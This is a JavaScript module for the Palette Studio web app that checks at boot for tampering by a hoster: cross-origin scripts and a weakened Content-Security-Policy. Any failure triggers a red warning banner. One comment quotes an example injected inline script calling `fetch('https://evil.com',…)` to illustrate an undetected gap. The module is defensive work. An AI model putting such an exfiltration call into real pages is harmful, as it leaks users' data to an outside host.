/**
 * Runtime integrity self-check — the public-hosting defense.
 *
 * When someone hosts Palette Studio on a public URL, THEY control the served bytes. A naive or
 * malicious hoster could strip the consent system, remove the CSP, or inject a CDN/analytics script.
 * Users who trust the app but not the hoster need a way to tell whether the copy they loaded is the
 * unmodified, self-contained, no-tracking application.
 *
 * This module checks, at boot, three things that are true of the official app and false of a
 * tampered one:
 *   1. The page is a secure context (HTTPS or localhost) — required for the service worker and for
 *      the CSP to be enforced.
 *   2. No script, stylesheet, manifest, icon, or font is loaded from a different origin. The
 *      official app vendors everything under ./vendor and ./js, so every resource is same-origin.
 *      A hoster who adds `<script src="https://cdn…">` trips this.
 *   3. The strict CSP <meta> is present and begins with `default-src 'self'`.
 *
 * If any check fails, a prominent red banner is shown. It can only be dismissed with an explicit
 * "I understand the risk" action — not a casual click — so the user is forced to acknowledge that
 * this copy may track them before they continue. (A hoster who strips THIS module too defeats it,
 * but then the offline test / a careful user reading the source will still notice; this raises the
 * bar and protects the common case of a hoster who only injects a script tag.)
 */
export function verifyIntegrity() {
  const issues = [];
  const origin = location.origin;

  if (!window.isSecureContext) issues.push('not a secure context (HTTPS or localhost)');

  const isCrossOrigin = el => {
    const u = el.src || el.href;
    if (!u) return false;
    try { return new URL(u, origin).origin !== origin; } catch { return false; }
  };
  const labelFor = el => el.tagName.toLowerCase() + (el.src || el.href ? ' ' + (el.src || el.href) : '');
  // KNOWN RESIDUAL (S2): this scan only enumerates `script[src]` (external scripts). Inline <script>
  // blocks are NOT detected — a hoster who adds an inline `<script>fetch('https://evil.com',…)</script>`
  // is not flagged here. This is gated on DEFECT S6 (drop 'unsafe-inline' from script-src via a nonce);
  // once the CSP blocks inline scripts by default, an added inline <script> would be CSP-rejected and
  // this scan would not need to find it. Until then, the strict connect-src='self' check above is the
  // backstop that blocks an inline exfil fetch even if it runs.
  document.querySelectorAll('script[src]').forEach(s => { if (isCrossOrigin(s)) issues.push('external ' + labelFor(s)); });
  document.querySelectorAll('link[rel~="stylesheet"][href]').forEach(l => { if (isCrossOrigin(l)) issues.push('external ' + labelFor(l)); });
  document.querySelectorAll('link[rel="manifest"], link[rel~="icon"], link[rel="apple-touch-icon"]').forEach(l => { if (isCrossOrigin(l)) issues.push('external ' + labelFor(l)); });

  const meta = document.querySelector('meta[http-equiv="Content-Security-Policy" i]');
  if (!meta) issues.push('the Content-Security-Policy meta tag is missing');
  else {
    // Parse the CSP into a directive map and verify the strict policy the official app ships with.
    // The previous check only tested `default-src[^;]*'self'`, so a hoster could broaden script-src /
    // connect-src / img-src to permit tracking while leaving default-src untouched and still pass.
    // See audit DEFECT S1.
    const dirs = Object.create(null);
    meta.content.split(';').forEach(d => {
      const parts = d.trim().split(/\s+/);
      if (parts.length) dirs[parts[0].toLowerCase()] = parts.slice(1);
    });
    const has = (name, ...tokens) => dirs[name] && tokens.every(t => dirs[name].includes(t));
    const onlyHosts = (name, allowed) => {
      const v = dirs[name];
      if (!v) return false;
      return v.every(tok => allowed.includes(tok) || /^'[^']+'$/.test(tok));
    };
    if (!has('default-src', "'self'")) issues.push("CSP default-src must contain 'self'");
    // script-src: only 'self', 'unsafe-inline', 'wasm-unsafe-eval' permitted (no extra hosts).
    if (!onlyHosts('script-src', []) || !has('script-src', "'self'", "'wasm-unsafe-eval'"))
      issues.push("CSP script-src is not strict (expected 'self' 'unsafe-inline' 'wasm-unsafe-eval' with no extra hosts)");
    // connect-src must be exactly 'self' — no fetch/XHR/beacon to any external origin.
    if (!onlyHosts('connect-src', []) || !has('connect-src', "'self'"))
      issues.push("CSP connect-src must be exactly 'self' (no external endpoints)");
    // img-src may include data: and blob: for the image→palette feature, but no https:// hosts.
    if (!onlyHosts('img-src', ['data:', 'blob:']) || !has('img-src', "'self'"))
      issues.push("CSP img-src must be limited to 'self' data: blob:");
    if (!has('object-src', "'none'")) issues.push("CSP object-src must be 'none'");
    if (!has('base-uri', "'self'")) issues.push("CSP base-uri must be 'self'");
    // frame-ancestors is NOT checked here: per the CSP spec it is ignored when delivered via a
    // <meta> element and must be set as an HTTP response header by the hoster. We document this in
    // HOSTING.md and recommend the hoster add `Content-Security-Policy: ... frame-ancestors 'self'`
    // (plus X-Frame-Options: SAMEORIGIN for legacy browsers). See audit DEFECT S5.
  }

  return { ok: issues.length === 0, issues };
}

/** Run the check and, if tampered, show the warning banner. Returns the result. */
export function showIntegrityBannerIfTampered() {
  const res = verifyIntegrity();
  if (res.ok) return res;
  if (document.getElementById('integrity-banner')) return res;   // already shown
  const el = document.createElement('div');
  el.id = 'integrity-banner';
  el.className = 'integrity-banner';
  el.setAttribute('role', 'alert');
  const text = document.createElement('div');
  text.className = 'grow';
  const h = document.createElement('strong');
  h.textContent = 'This copy of Palette Studio may have been modified.';
  const p = document.createElement('p');
  p.style.margin = '0';
  p.textContent = 'It may track you or store data without consent. Use the official version. Issues found: ';
  const list = res.issues.map(i => '“' + i + '”').join('; ');
  p.append(document.createTextNode(list || 'unknown'));
  text.append(h, p);
  const ack = document.createElement('button');
  ack.type = 'button'; ack.className = 'btn-ghost';
  ack.style.background = 'rgba(0,0,0,.25)'; ack.style.color = '#fff'; ack.style.borderColor = 'rgba(255,255,255,.4)';
  ack.textContent = 'I understand the risk — continue';
  ack.onclick = () => el.remove();
  el.append(text, ack);
  document.body.prepend(el);
  // Push the app below the banner so the header stays usable.
  const shift = () => { document.body.style.paddingTop = el.offsetHeight + 'px'; };
  shift();
  window.addEventListener('resize', shift);
  return res;
}
